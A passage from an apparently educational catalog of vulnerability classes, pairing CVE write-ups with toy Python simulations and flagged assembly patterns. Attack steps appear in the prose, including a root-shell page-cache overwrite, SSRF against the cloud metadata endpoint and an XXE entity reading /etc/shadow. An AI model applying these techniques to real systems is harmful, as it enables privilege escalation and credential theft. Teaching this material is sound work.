      'the exploit corrupted the current thread\'s PreviousMode field via an IOCTL vulnerability, granting a ' +
      'user-mode thread the ability to read and write arbitrary kernel memory through legitimate ' +
      'Nt(Read|Write)VirtualMemory syscalls — no code injection or control-flow hijack required. Lazarus used ' +
      'this primitive to deploy the FudModule rootkit via Direct Kernel Object Manipulation (DKOM), disabling ' +
      'CrowdStrike Falcon, Microsoft Defender, and other security products by zeroing their kernel callback ' +
      'registrations. Data-Oriented Programming, formalized at IEEE S&P 2016, demonstrated that chaining ' +
      'non-control-data corruptions through loop dispatchers creates a Turing-complete attack language — ' +
      'researchers identified 7518 data-oriented gadgets across 9 real-world programs. CVE-2024-50264 (Linux ' +
      'AF_VSOCK, Pwnie Award 2025 Best Privilege Escalation) used data-only techniques to overwrite cred_struct ' +
      'uid/gid fields to zero without any control-flow hijack. ' +
      'In the assembly, movl corrupts the uid, gid, and is_admin fields at their stack offsets without touching ' +
      'any function pointer or return address; cmpl in check_access reads the corrupted is_admin value and the ' +
      'legitimate branch grants access — the control flow is valid per CFI, but the data is attacker-controlled.',
    code:
`# CVE pattern: non-control data corruption bypasses CFI — data-only to root
class Credentials:
    def __init__(self, uid, gid, is_admin):
        self.uid = uid
        self.gid = gid
        self.is_admin = is_admin
        self.token = uid * 31 + gid

    def check_access(self, required):
        if self.is_admin == 1:
            result = 1
        elif self.uid < required:
            result = 0
        else:
            result = 0
        return result

class KernelThread:
    def __init__(self, prev_mode, cred):
        self.prev_mode = prev_mode
        self.cred_uid = cred
        self.escalated = 0

    def corrupt_data(self, new_uid, new_admin):
        self.cred_uid = new_uid
        self.escalated = new_admin
        return self.escalated

cred = Credentials(1000, 1000, 0)
thread = KernelThread(1, cred.uid)
access_before = cred.check_access(0)
cred.uid = 0
cred.gid = 0
cred.is_admin = 1
thread.corrupt_data(0, 1)
access_after = cred.check_access(0)
result = access_after + thread.escalated
print(result)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl corrupts the uid, gid, and is_admin fields at their stack offsets without touching any function pointer or return address; cmpl in check_access reads the corrupted is_admin value and the legitimate branch grants access — the control flow is completely valid per CFI verification, but the data driving the security decision is attacker-controlled',
    },
  },
  {
    id: 'signal-handler-race',
    name: 'SIGNAL HANDLER RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Async signal interrupts a non-reentrant function; the handler re-enters the same function, corrupting heap metadata for remote code execution.',
    explanation:
      'Signal handler race conditions (CWE-364 / CWE-479) occur when an asynchronous signal — such as SIGALRM — ' +
      'fires while the main program is executing a non-reentrant function like malloc() or free(). If the signal ' +
      'handler itself calls a function that internally uses the same allocator (e.g. syslog() which calls malloc()), the ' +
      'heap allocator is re-entered in an inconsistent state: metadata pointers (fd/bk) are only partially updated, ' +
      'and the second malloc() corrupts them, giving the attacker an arbitrary-write primitive or control of a ' +
      'function pointer. CVE-2024-6387 (regreSSHion, CVSS 8.1) is the definitive example: OpenSSH\'s sshd fires ' +
      'SIGALRM when a client fails to authenticate within LoginGraceTime (120 seconds). The handler calls syslog() — ' +
      'which calls malloc() — while the main thread\'s public-key parser is mid-malloc. The heap metadata corruption ' +
      'lets a remote unauthenticated attacker achieve RCE as root on glibc-based Linux systems. This is a regression ' +
      'of CVE-2006-5051, the original 2006 OpenSSH signal handler race discovered by Mark Dowd, which was inadvertently ' +
      'reintroduced in OpenSSH 8.5p1 (2020). Over 14 million sshd instances were exposed at disclosure. ' +
      'In the assembly, malloc_begin\'s movl sets in_use=1 and writes fd_ptr; the signal handler\'s reenter_malloc ' +
      'checks in_use via cmpl and overwrites bk_ptr with the attacker\'s payload while fd_ptr is still mid-update — ' +
      'addl in read_metadata combines the partial fd_ptr with the corrupted bk_ptr, simulating the heap metadata ' +
      'corruption that gives the attacker an arbitrary-write primitive.',
    code:
`# CVE pattern: SIGALRM interrupts malloc — handler re-enters heap allocator
class HeapState:
    def __init__(self, capacity):
        self.capacity = capacity
        self.in_use = 0
        self.fd_ptr = 0
        self.bk_ptr = 0
        self.corrupted = 0

    def malloc_begin(self, size):
        self.in_use = 1
        self.fd_ptr = size * 8
        return self.fd_ptr

    def reenter_malloc(self, payload):
        if self.in_use == 1:
            self.bk_ptr = payload
            self.corrupted = 1
        return self.corrupted

    def read_metadata(self):
        result = self.fd_ptr + self.bk_ptr
        return result

class SshdServer:
    def __init__(self, grace_time):
        self.grace_time = grace_time
        self.alarm_fired = 0
        self.syslog_buf = 0
        self.exploited = 0

    def begin_auth(self, key_size):
        self.syslog_buf = key_size * 4
        return self.syslog_buf

    def handle_sigalrm(self):
        self.alarm_fired = 1
        self.exploited = self.alarm_fired
        return self.exploited

heap = HeapState(4096)
sshd = SshdServer(120)
sshd.begin_auth(256)
heap.malloc_begin(64)
sshd.handle_sigalrm()
heap.reenter_malloc(3735928559)
corrupted = heap.read_metadata()
print(corrupted)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'addl'],
      description: 'movl sets in_use=1 and writes fd_ptr during malloc_begin while the allocation is incomplete; cmpl in reenter_malloc checks in_use==1 — the signal handler re-enters mid-allocation and movl overwrites bk_ptr with the attacker\'s payload (0xDEADBEEF); addl in read_metadata sums the partial fd_ptr with corrupted bk_ptr, simulating the heap metadata corruption from a non-reentrant malloc interrupted by SIGALRM',
    },
  },
  {
    id: 'io-uring-page-uaf',
    name: 'IO_URING PAGE UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Buffer ring mmap persists after unregister frees the pages, giving userspace read/write access to recycled kernel objects for data-only privilege escalation.',
    explanation:
      'io_uring page use-after-free (CWE-416) exploits a lifecycle mismatch in the Linux kernel\'s io_uring ' +
      'async I/O subsystem: a user registers a provided buffer ring via IORING_REGISTER_PBUF_RING, maps it ' +
      'into userspace with mmap(), then unregisters it — the kernel frees the underlying pages and returns them ' +
      'to the page allocator, but the userspace VM_PFNMAP mapping is never torn down. The application retains ' +
      'a valid virtual address pointing to freed physical pages that the kernel reallocates for other objects. ' +
      'CVE-2024-0582 (Linux 6.4–6.7, discovered by Jann Horn of Google Project Zero) demonstrated this exact ' +
      'primitive: once freed pages are reclaimed by the SLAB allocator for credential structures (struct cred), ' +
      'the attacker reads the cred\'s uid/gid through the stale mapping, overwrites uid=0 and gid=0, and achieves ' +
      'root — a pure data-only exploit requiring no ROP chain, bypassing CFI and stack canaries entirely. ' +
      'CVE-2026-43494 (PinTheft) exploited a related page-pinning flaw where io_uring zerocopy and RDS failed ' +
      'to reset op_nents, creating a reference-counting anomaly on pinned pages that led to the same freed-page ' +
      'read/write primitive. CVE-2021-41073 (loop_rw_iter, IORING_OP_PROVIDE_BUFFERS) was an earlier variant. ' +
      'Google banned io_uring in ChromeOS and Android (2023) after cataloging over 60% of Linux kernel exploits ' +
      'targeting it. In the assembly, movl writes the registered buffer address into the ring slot; after unregister, ' +
      'the same movl writes attacker data through the stale mapping into the freed page — addl in read_cred sums ' +
      'the overwritten uid (0) with gid (0), confirming the data-only privilege escalation succeeded.',
    code:
`# CVE pattern: io_uring buffer ring mmap outlives free — page UAF to root
class PageAllocator:
    def __init__(self, capacity):
        self.capacity = capacity
        self.page_data = 0
        self.freed = 0
        self.reused_by = 0

    def alloc_page(self, data):
        self.page_data = data
        return self.page_data

    def free_page(self):
        self.freed = 1
        return self.freed

class BufferRing:
    def __init__(self, ring_id):
        self.ring_id = ring_id
        self.mapped = 0
        self.registered = 0

    def register_and_mmap(self, page):
        self.registered = 1
        self.mapped = 1
        return page.page_data

    def unregister(self, page):
        page.free_page()
        self.registered = 0
        return self.registered

class CredStruct:
    def __init__(self, uid, gid):
        self.uid = uid
        self.gid = gid
        self.cap = 0

    def read_cred(self):
        result = self.uid + self.gid
        return result

page = PageAllocator(4096)
page.alloc_page(305419896)
ring = BufferRing(1)
ring.register_and_mmap(page)
ring.unregister(page)
page.reused_by = 1
cred = CredStruct(1000, 1000)
cred.uid = 0
cred.gid = 0
escalated = cred.read_cred()
print(escalated)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes the buffer ring data into the page slot during register_and_mmap; after unregister frees the page (movl sets freed=1), the stale mmap mapping persists — movl overwrites uid and gid to 0 through the dangling mapping; addl in read_cred sums uid + gid, confirming the data-only privilege escalation to root via the recycled page',
    },
  },
  {
    id: 'dirty-frag',
    name: 'DIRTY FRAG',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'ESP in-place decryption overwrites spliced page-cache fragments, letting an unprivileged user corrupt any readable file for deterministic privilege escalation.',
    explanation:
      'Dirty Frag (CVE-2026-43284 / CVE-2026-43500, CVSS 8.8) exploits a logic flaw in the Linux kernel\'s IPsec ' +
      'ESP receive fast path: when an sk_buff carries paged fragments not privately owned by the kernel — page-cache ' +
      'pages planted via splice(2) and vmsplice(2) — the ESP decryption path writes directly over those externally-backed ' +
      'pages without verifying fragment ownership, silently corrupting the file\'s in-memory representation. ' +
      'The exploit opens a pipe, uses vmsplice() to attach a page from /usr/bin/su\'s page cache, configures an XFRM ' +
      'Security Association with an attacker-chosen cipher and key, then splices the pipe into a UDP socket with ESP ' +
      'encapsulation and sends a crafted datagram to loopback. The kernel decrypts in-place, depositing a 192-byte ' +
      'x86_64 root-shell stub directly into su\'s cached pages — running su then spawns a root shell. Introduced in ' +
      'January 2017 by commit cac2661c53f3, the flaw affected every major Linux distribution for nine years. ' +
      'CVE-2026-43500 covers a parallel flaw where rxkad_verify_packet_1() performs in-place fcrypt decryption into ' +
      'the page cache. Unlike Dirty Pipe (CVE-2022-0847) which relied on a pipe-buffer flag race, Dirty Frag is a ' +
      'deterministic logic flaw with near-100% success rate and no kernel panic risk — Microsoft observed active ' +
      'exploitation in May 2026. ' +
      'In the assembly, movl stores the original file data into the CachedFile stack slot; splice_attach\'s movl copies ' +
      'the reference into frag_data without setting frag_owned — esp_decrypt\'s cmpl checks frag_owned == 0 and movl ' +
      'overwrites page.data with the attacker\'s ciphertext payload (0xDEADBEEF), corrupting the read-only page cache ' +
      'without any COW trigger or permission check.',
    code:
`# CVE pattern: ESP decrypts in-place over spliced page-cache frag — root
class CachedFile:
    def __init__(self, data, perms):
        self.data = data
        self.perms = perms
        self.dirty = 0

    def read(self):
        result = self.data + self.perms
        return result

class SkBuff:
    def __init__(self, size):
        self.size = size
        self.frag_data = 0
        self.frag_owned = 0
        self.ready = 0

    def splice_attach(self, page):
        self.frag_data = page.data
        self.frag_owned = 0
        self.ready = 1
        return self.frag_data

    def esp_decrypt(self, page, ciphertext):
        if self.frag_owned == 0:
            page.data = ciphertext
        return page.data

su = CachedFile(4196352, 755)
skb = SkBuff(1500)
skb.splice_attach(su)
payload = 3735928559
skb.esp_decrypt(su, payload)
hijacked = su.read()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl stores the original file data into the CachedFile stack slot; splice_attach\'s movl copies the page reference into frag_data without setting frag_owned — esp_decrypt\'s cmpl checks frag_owned == 0 and the branch allows movl to overwrite page.data with the attacker\'s ESP ciphertext payload (0xDEADBEEF), corrupting the read-only page cache without any COW or permission check',
    },
  },
  {
    id: 'ghostrace-src',
    name: 'GHOSTRACE SPECULATIVE RACE',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'CPU speculatively bypasses synchronization primitives, causing speculative concurrent use-after-free (SCUAF) that leaks freed kernel data via cache side-channel.',
    explanation:
      'GhostRace / Speculative Race Conditions (CVE-2024-2193, USENIX Security 2024) exploits the fact that ' +
      'all common synchronization primitives — spinlocks, mutexes, rwlocks, seqlocks, RCU — are ultimately ' +
      'implemented via conditional branches. When the CPU mispredicts the branch guarding a lock\'s spin-wait ' +
      'loop, it speculatively executes the critical section as if the lock were free, even while another thread ' +
      'holds it. If the lock-holder frees an object inside the critical section, the speculatively-executing ' +
      'thread performs a Speculative Concurrent Use-After-Free (SCUAF): it reads the freed memory (now ' +
      'containing attacker-sprayed data), uses the value to index a probe array, and leaves a cache-timing ' +
      'side-channel trace that persists after speculative rollback. VU Amsterdam and IBM Research found 1,283 ' +
      'exploitable SCUAF gadgets in the Linux kernel and demonstrated a 12 KB/s leak rate. GhostRace affects ' +
      'all major architectures — Intel, AMD, ARM, IBM — since every ISA implements synchronization via ' +
      'conditional branches subject to branch misprediction. Unlike Spectre v1 (bounds check bypass), ' +
      'GhostRace bypasses synchronization, not array bounds, combining speculative execution with race ' +
      'conditions in a novel way. The proposed mitigation — serializing instructions (LFENCE) inside every ' +
      'lock primitive — was rejected by Linux kernel developers due to approximately 5% geomean performance ' +
      'overhead, leaving the attack surface open. CVE-2024-26602 covers the Xen hypervisor\'s exposure to ' +
      'the same class. ' +
      'In the assembly, `cmpl` checks the lock\'s held field but the branch predictor, trained by five unlocked ' +
      'iterations, speculates "not held" even after acquire; `movl` loads the sprayed value (0xDEADBEEF) from ' +
      'the freed object during the speculative window; `imull` multiplies it by 256 to compute the cache probe ' +
      'index — no LFENCE serializing instruction appears between the lock check and the data load.',
    code:
`# CVE pattern: CPU speculates past spinlock — SCUAF leaks freed data
class SharedBuf:
    def __init__(self, secret, canary):
        self.secret = secret
        self.canary = canary
        self.freed = 0

class SpinLock:
    def __init__(self):
        self.held = 0

    def acquire(self):
        self.held = 1
        return self.held

    def release(self):
        self.held = 0
        return self.held

class SpecThread:
    def __init__(self, probe_sz):
        self.probe_sz = probe_sz
        self.result = 0
        self.leaked = 0

    def guarded_read(self, lock, buf):
        if lock.held == 0:
            value = buf.secret + buf.canary
        else:
            value = buf.secret
        self.result = value * 256
        return self.result

    def flush_reload(self):
        self.leaked = self.result + self.probe_sz
        return self.leaked

buf = SharedBuf(3405691582, 305419896)
lock = SpinLock()
spec = SpecThread(256)
i = 0
while i < 5:
    spec.guarded_read(lock, buf)
    i += 1
buf.freed = 1
buf.secret = 3735928559
buf.canary = 3735928559
lock.acquire()
leaked = spec.guarded_read(lock, buf)
timing = spec.flush_reload()
print(timing)
`,
    badAsm: {
      patterns: ['cmpl', 'imull'],
      description: 'cmpl checks the spinlock\'s held field but the branch predictor, trained by five unlocked iterations, speculates "not held" even after acquire(); movl loads the sprayed freed value (0xDEADBEEF) from the same stack offset during the speculative window; imull multiplies it by 256 to compute the cache probe line index — no LFENCE serializing instruction appears between the lock check and the data load, leaving the SCUAF speculative window wide open',
    },
  },
  {
    id: 'sql-injection',
    name: 'SQL INJECTION',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'Unsanitized user input concatenated into a SQL query lets an attacker execute arbitrary database commands, exfiltrate data, or escalate to OS-level code execution.',
    explanation:
      'SQL injection (CWE-89) occurs when user-supplied input is concatenated directly into a SQL query ' +
      'string without parameterization or escaping. The attacker terminates the intended query with a quote ' +
      'and semicolon, then appends arbitrary SQL — SELECT to exfiltrate data, UNION to combine results from ' +
      'other tables, UPDATE/DELETE to modify or destroy records, or stacked queries to execute OS commands ' +
      'via xp_cmdshell or INTO OUTFILE. ' +
      'CVE-2023-34362 (MOVEit Transfer, CVSS 9.8) was mass-exploited by the Cl0p ransomware gang in May 2023: ' +
      'a SQL injection in the file-transfer web interface allowed unauthenticated attackers to install the ' +
      'LEMURLOOT web shell, exfiltrating data from over 2,500 organizations including the BBC, British Airways, ' +
      'and US government agencies — the largest single-vulnerability breach campaign in history. ' +
      'CVE-2024-22120 (Zabbix Server, CVSS 9.1) allowed time-based blind SQL injection via the audit log\'s ' +
      'unsanitized clientip field, escalating to remote code execution on the monitoring server. SQLi has ranked ' +
      'in the CWE Top 25 every year since the list\'s creation; CISA issued a "Secure by Design" alert in 2024 ' +
      'urging elimination of SQL injection at the language level via parameterized queries. ' +
      'In the assembly, movl loads the attacker-supplied payload value into a stack slot; addl concatenates it ' +
      'directly with the base query value — no intervening sanitization (cmpl/je guard) appears between the ' +
      'user input load and the query execution call, letting the injected payload pass through intact.',
    code:
`# CVE pattern: user input concatenated into SQL query — full DB access
class QueryBuilder:
    def __init__(self, base_query):
        self.base_query = base_query
        self.param_count = 0
        self.executed = 0

    def add_param(self, user_input):
        self.base_query += user_input
        self.param_count += 1
        return self.base_query

    def execute(self):
        result = self.base_query
        self.executed = 1
        return result

class Database:
    def __init__(self, secret_table):
        self.secret_table = secret_table
        self.rows_leaked = 0

    def run_query(self, query_val):
        self.rows_leaked = query_val + self.secret_table
        return self.rows_leaked

qb = QueryBuilder(1000)
malicious_input = 1094795585
qb.add_param(malicious_input)
query = qb.execute()
db = Database(3735928559)
leaked = db.run_query(query)
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl concatenates the attacker-supplied payload (0x41414141) directly into the base_query value with no sanitization; movl loads the combined query into the argument slot for execute — no bounds check or character filter (cmpl guard) appears between the user input load and the query dispatch, letting injected SQL commands reach the database engine intact',
    },
  },
  {
    id: 'path-traversal',
    name: 'PATH TRAVERSAL',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'User-controlled path sequences escape the restricted directory, exposing arbitrary files on the filesystem.',
    explanation:
      'Path traversal (CWE-22) occurs when user-supplied input containing directory traversal sequences — such ' +
      'as ../ or encoded variants (%2e%2e%2f) — is concatenated into a file-path construction without validation. ' +
      'The resolved path escapes the application\'s intended directory root and reaches arbitrary files on the ' +
      'filesystem: /etc/shadow, private keys, application secrets, and database credentials. ' +
      'CWE-22 ranked third in CISA\'s Known Exploited Vulnerabilities catalog in 2025 with 13 entries, prompting ' +
      'CISA to issue a dedicated "Secure by Design" alert urging elimination of the entire bug class. ' +
      'CVE-2024-23897 (Jenkins CLI, CVSS 9.8) used @ argument expansion to read arbitrary files from the ' +
      'controller — secrets, SSH keys, and build credentials were exfiltrated from thousands of Jenkins servers ' +
      'within hours of disclosure. CVE-2025-64446 (Fortinet FortiWeb, CVSS 9.8) exploited relative path traversal ' +
      'in pre-authentication request routing to execute privileged commands as administrator, achieving unauthenticated ' +
      'RCE on enterprise web application firewalls. CVE-2025-9713 (Ivanti Endpoint Manager) bypassed file-path ' +
      'validation during file-system operations to place or execute arbitrary files outside authorized locations. ' +
      'In the assembly, `addl` combines the base_dir value with the user-supplied traversal offset without any ' +
      'intervening `cmpl` guard — the result underflows past the directory root, and `movl` reads file content from the ' +
      'unrestricted path directly into the response buffer.',
    code:
`# CVE pattern: ../ sequences escape base_dir — reads arbitrary files
class FileServer:
    def __init__(self, base_dir, depth):
        self.base_dir = base_dir
        self.depth = depth
        self.served = 0
        self.leaked = 0

    def resolve_path(self, user_path):
        resolved = self.base_dir + user_path
        self.served += 1
        return resolved

    def read_file(self, resolved):
        if resolved < self.base_dir:
            self.leaked = resolved
        else:
            self.leaked = 0
        return self.leaked

class Attacker:
    def __init__(self, target):
        self.target = target
        self.traversals = 0
        self.payload = 0

    def build_payload(self, levels):
        offset = 0
        i = 0
        while i < levels:
            offset -= 4096
            self.traversals += 1
            i += 1
        self.payload = offset + self.target
        return self.payload

server = FileServer(1048576, 3)
attacker = Attacker(3735928559)
payload = attacker.build_payload(6)
resolved = server.resolve_path(payload)
leaked = server.read_file(resolved)
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl combines the base_dir value with the attacker-supplied traversal offset (negative from ../ sequences) without any bounds check; the resolved path underflows past the directory root — movl reads the leaked file content from the unrestricted path into the response, exposing /etc/shadow, private keys, and application secrets',
    },
  },
  {
    id: 'ssrf',
    name: 'SERVER-SIDE REQUEST FORGERY',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'User-controlled URLs trick the server into making requests to internal services, leaking cloud credentials and enabling lateral movement.',
    explanation:
      'Server-Side Request Forgery (CWE-918) occurs when an application fetches a remote resource using a ' +
      'user-supplied URL without validating the destination. The attacker points the URL at internal services — ' +
      'most critically the cloud metadata endpoint at 169.254.169.254 — to steal IAM credentials, API keys, and ' +
      'instance secrets. Once credentials are exfiltrated, the attacker pivots laterally across the cloud tenant. ' +
      'CVE-2024-21893 (Ivanti Connect Secure SAML, CVSS 8.2) exploited SSRF in the SAML XML signature retrieval ' +
      'method to bypass authentication and chain into CVE-2024-21887 for unauthenticated RCE on enterprise VPN ' +
      'appliances — actively exploited by multiple APT groups in early 2024. CVE-2025-29972 (Azure Storage Resource ' +
      'Provider) allowed SSRF against internal Azure infrastructure, enabling attackers to retrieve managed identity ' +
      'tokens and access cross-tenant resources. SonicWall reported a 452% increase in SSRF attacks from 2023 to ' +
      '2024, driven by AI-powered URL fuzzing tools. SSRF ranked in the OWASP Top 10 (A10:2021) and CISA issued ' +
      'advisories urging allowlist-only URL validation. In the assembly, movl loads the attacker-controlled metadata ' +
      'address (0xA9FEA9FE = 169.254.169.254) into the request target register; addl appends the credential path ' +
      'offset — no cmpl guard validates the destination before the fetch is dispatched, and the response value is ' +
      'stored directly into attacker-readable memory.',
    code:
`# CVE pattern: user-controlled URL fetches internal metadata — leaks IAM creds
class HttpClient:
    def __init__(self, allow_internal):
        self.allow_internal = allow_internal
        self.requests_made = 0
        self.last_response = 0

    def fetch(self, url):
        self.requests_made += 1
        self.last_response = url
        return self.last_response

class MetadataService:
    def __init__(self):
        self.base_addr = 2852039166
        self.iam_path = 4096
        self.secret_token = 3735928559

    def handle_request(self, requested_addr):
        if requested_addr == self.base_addr + self.iam_path:
            return self.secret_token
        return 0

class Attacker:
    def __init__(self):
        self.target = 2852039166
        self.cred_offset = 4096
        self.stolen_creds = 0

    def build_ssrf_url(self):
        payload = self.target + self.cred_offset
        return payload

    def exfiltrate(self, response):
        self.stolen_creds = response
        return self.stolen_creds

client = HttpClient(0)
metadata = MetadataService()
attacker = Attacker()
ssrf_url = attacker.build_ssrf_url()
response = client.fetch(ssrf_url)
token = metadata.handle_request(response)
stolen = attacker.exfiltrate(token)
print(stolen)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads the attacker-controlled metadata address (0xA9FEA9FE = 169.254.169.254) into the request target; addl appends the IAM credential path offset without any destination validation — no cmpl guard checks whether the target is internal before dispatching the fetch, letting the cloud metadata response (secret_token) flow directly into attacker-readable memory via movl',
    },
  },
  {
    id: 'insecure-deser',
    name: 'INSECURE DESERIALIZATION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Untrusted serialized object is deserialized without validation, letting an attacker inject a crafted payload that triggers arbitrary code execution.',
    explanation:
      'Insecure deserialization (CWE-502) occurs when an application reconstructs objects from untrusted serialized ' +
      'data — Java ObjectInputStream, PHP unserialize(), Python pickle, .NET BinaryFormatter — without validating the ' +
      'type or contents. An attacker crafts a serialized object with a malicious type tag and payload: upon ' +
      'deserialization, the runtime invokes the object\'s constructor, __reduce__, readObject(), or __wakeup() method, ' +
      'which executes attacker-controlled code. No authentication or special privileges are required — the serialized ' +
      'stream itself IS the exploit. ' +
      'CVE-2025-59287 (Microsoft WSUS, CVSS 9.8) exploited unsafe deserialization in WSUS reporting web services: ' +
      'a remote unauthenticated attacker sent crafted serialized requests to execute arbitrary code as SYSTEM on ' +
      'Windows Server — actively exploited within days of disclosure. CVE-2025-55182 (React Server Components, ' +
      'CVSS 10.0) achieved pre-auth RCE via the React Flight protocol\'s deserialization of promise chains and ' +
      'nested references, allowing file reads, process spawning, and arbitrary command execution across React, ' +
      'Next.js, and Remix applications — Microsoft and Palo Alto Unit 42 issued emergency advisories. ' +
      'CVE-2025-49113 (Roundcube Webmail, CVSS 9.9) turned PHP object deserialization into authenticated RCE. ' +
      'In the assembly, `movl` loads the attacker-supplied type_tag (99, outside the expected range) and payload ' +
      '(0xDEADBEEF) into stack slots; no `cmpl` type-whitelist guard rejects the unknown tag before `addl` passes ' +
      'the raw payload to the execution path — the deserialized object\'s payload flows directly into the result ' +
      'register as if it were trusted application data.',
    code:
`# CVE pattern: untrusted payload deserialized — attacker object triggers RCE
class SerializedObj:
    def __init__(self, type_tag, payload):
        self.type_tag = type_tag
        self.payload = payload
        self.verified = 0

    def get_payload(self):
        result = self.payload
        return result

class Deserializer:
    def __init__(self, max_types):
        self.max_types = max_types
        self.exec_count = 0
        self.last_result = 0

    def process(self, obj):
        if obj.type_tag == 1:
            self.last_result = obj.get_payload()
        elif obj.type_tag == 2:
            self.last_result = obj.get_payload() * 2
        else:
            self.last_result = obj.get_payload()
        self.exec_count += 1
        return self.last_result

trusted = SerializedObj(1, 100)
malicious = SerializedObj(99, 3735928559)
deser = Deserializer(2)
deser.process(trusted)
hijacked = deser.process(malicious)
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl loads the attacker-supplied type_tag (99) and payload (0xDEADBEEF) into stack slots; cmpl checks type_tag against known types (1, 2) but the else branch passes the payload through without rejection — no type-whitelist guard blocks the unknown tag, so the deserialized attacker payload flows directly into the result as executable data',
    },
  },
  {
    id: 'xxe-injection',
    name: 'XXE INJECTION',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'XML parser resolves attacker-supplied external entity references, reading arbitrary files and enabling SSRF or remote code execution.',
    explanation:
      'XML External Entity injection (CWE-611) occurs when an XML parser processes input containing external entity ' +
      'declarations — such as <!ENTITY xxe SYSTEM "file:///etc/shadow"> — without disabling DTD resolution. The parser ' +
      'faithfully resolves the entity reference, reading arbitrary files from the server filesystem and embedding their ' +
      'contents into the XML output. Beyond file disclosure, out-of-band (OOB) XXE sends exfiltrated data to an ' +
      'attacker-controlled server via HTTP or DNS, bypassing firewalls that block inline responses. XXE can also escalate ' +
      'to SSRF (reaching internal services like cloud metadata endpoints) or denial-of-service via recursive entity ' +
      'expansion (the "Billion Laughs" attack). ' +
      'CVE-2024-34102 (CosmicSting, CVSS 9.8) exploited XXE in Adobe Commerce and Magento\'s deserialization pipeline: ' +
      'unauthenticated attackers extracted the secret encryption key from app/etc/env.php, gaining API write access to ' +
      'inject payment skimmers — Sansec reported hacks at a rate of 3 to 5 stores per hour, with 5% of all Magento ' +
      'stores compromised. CVE-2025-68493 (Apache Struts S2-069, CVSS 8.1) allowed XXE via the XWork XML configuration ' +
      'parser, affecting all Struts versions from 2.0.0 through 6.1.0 — two affected version ranges are end-of-life ' +
      'with no fix available. CVE-2025-66516 (Apache Tika) enabled XXE through embedded XFA content in PDF files, ' +
      'exposing over 500 internet-facing instances to file read, SSRF, and RCE. OWASP ranks XXE as A05:2021 ' +
      '(Security Misconfiguration). ' +
      'In the assembly, `movl` loads the attacker-crafted entity target (the shadow file reference) into a stack ' +
      'slot; `addl` in parse_entity increments entity_count with no DTD-resolution restriction — expand_output\'s ' +
      '`movl` copies the resolved file contents directly into the parser output, and exfiltrate\'s `movl` stores ' +
      'them into attacker-readable memory with no entity validation or allowlist check.',
    code:
`# CVE pattern: XML parser resolves external entity — reads arbitrary files
class XMLParser:
    def __init__(self, max_depth):
        self.max_depth = max_depth
        self.entity_count = 0
        self.resolved = 0
        self.output = 0

    def parse_entity(self, entity_ref, target):
        self.entity_count += 1
        self.resolved = target
        return self.resolved

    def expand_output(self):
        self.output = self.resolved
        return self.output

class FileSystem:
    def __init__(self, passwd, shadow):
        self.passwd = passwd
        self.shadow = shadow
        self.reads = 0

    def read_file(self, path_id):
        self.reads += 1
        if path_id == 1:
            return self.passwd
        elif path_id == 2:
            return self.shadow
        return 0

class Attacker:
    def __init__(self):
        self.stolen = 0
        self.target_file = 0

    def craft_dtd(self, file_id):
        self.target_file = file_id
        return self.target_file

    def exfiltrate(self, data):
        self.stolen = data
        return self.stolen

parser = XMLParser(10)
fs = FileSystem(1094795585, 3735928559)
attacker = Attacker()
entity = attacker.craft_dtd(2)
file_data = fs.read_file(entity)
parser.parse_entity(1, file_data)
expanded = parser.expand_output()
stolen = attacker.exfiltrate(expanded)
print(stolen)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads the attacker-crafted entity target (referencing /etc/shadow) into a stack slot; parse_entity\'s addl increments entity_count without any DTD-resolution restriction — expand_output\'s movl copies the resolved file contents directly into the parser output, and exfiltrate\'s movl stores them into attacker-readable memory with no entity validation or allowlist check',
    },
  },
  {
    id: 'tcache-poison',
    name: 'TCACHE POISONING',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted free-list pointer in a tcache bin makes malloc return an arbitrary address, giving the attacker a controlled write into any memory region.',
    explanation:
      'Tcache poisoning (CWE-416 / CWE-122 adjacent) corrupts the singly-linked free list in glibc\'s per-thread ' +
      'tcache bins. When a chunk is freed into the tcache, its first 8 bytes (the fd pointer) point to the previously ' +
      'freed chunk in the same size class. If an attacker can write to a freed chunk — via a use-after-free, double-free, ' +
      'or heap overflow — they overwrite the fd pointer with an arbitrary target address. The next two malloc calls of ' +
      'that size class first return the legitimately freed chunk, then return the attacker\'s fake address — giving a ' +
      'controlled write anywhere in the process address space. The attacker typically targets __free_hook (pre-glibc 2.34), ' +
      'GOT entries, or stack return addresses to redirect control flow to system("/bin/sh"). ' +
      'CVE-2024-1086 (Linux netfilter nf_tables, CVSS 7.8, CISA KEV) used a double-free in nft_verdict_init() to poison ' +
      'the allocator free list and achieve arbitrary page-table writes, escalating to root on all kernels 3.15 through ' +
      '6.8 — actively exploited in RansomHub and Akira ransomware campaigns throughout 2025. CVE-2023-4911 (Looney ' +
      'Tunables, glibc ld.so, CVSS 7.8) exploited a GLIBC_TUNABLES buffer overflow to corrupt tcache metadata in the ' +
      'dynamic linker itself, achieving root on Debian, Ubuntu, and Fedora. glibc 2.32 added safe-linking (XOR-encrypting ' +
      'fd pointers with a per-thread random key) as a mitigation, but it is bypassable once the attacker leaks the heap ' +
      'base address via an information disclosure primitive. ' +
      'In the assembly, movl overwrites the head_fd field (the tcache bin\'s forward pointer) with the attacker\'s target ' +
      'address; malloc_from_bin\'s movl reads this corrupted pointer and returns it as the next allocation — the subsequent ' +
      'movl writes 0xDEADBEEF into the overlapping TargetStruct\'s func_ptr field, and addl in dispatch combines it with ' +
